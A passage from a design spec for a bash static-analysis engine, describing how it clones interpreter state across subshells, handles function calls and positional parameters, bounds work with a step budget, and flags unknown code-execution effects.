- Σ is cloned (never shared) across subshells, each pipeline stage, background/coprocess jobs, command/process substitutions, and each arm of an undecidable branch. Function calls are the bash-faithful exception: `callFunc` executes the body against the caller's Σ, with only the positional parameters (`0`, `#`, `@`, `*`, `1..9` — a fixed set, so an argument past the ninth persists) saved and restored — state changes persist to the caller; a body containing `shift` or `set --` (`funcRebindsPositional`) additionally invalidates the callee's `1..9` (unset) and `@`/`*` (unknown) before the body runs, since rebinding is not modelled — in-body reads degrade to ⊤.
- The step budget strictly bounds the work: every statement, redirection and loop iteration charges `step()`.
- `isTopEffect(e)` identifies the ⊤ effect as `Kind == CodeExec` with a top (`{arbitrary}`) target; `ExecResult.HasTop()` scans for it and `Conservative` is true whenever one is present.
- The final effect set is canonicalized through `engine.NewReport().Normalize()`.
- An input redirection's taint contribution is scoped to its statement (saved/restored), so it cannot leak into a following statement.

## Related Specs

- [Bash Frontend](README.md) — domain overview.
- [Parse & Normalize](parse-normalize.md) — produces the syntax tree and `Program` this component interprets.
- [Command Wrappers](wrappers.md) — the wrapper inventory behind the peeled `Wrapper` chains and their payload channels.
- [Binding](../binding.md) — supplies the `Resolver` implementation (`bind.Binder.BindBash`).
- [Knowledge Base](../knowledge-base.md) — the effect signatures behind the resolver.
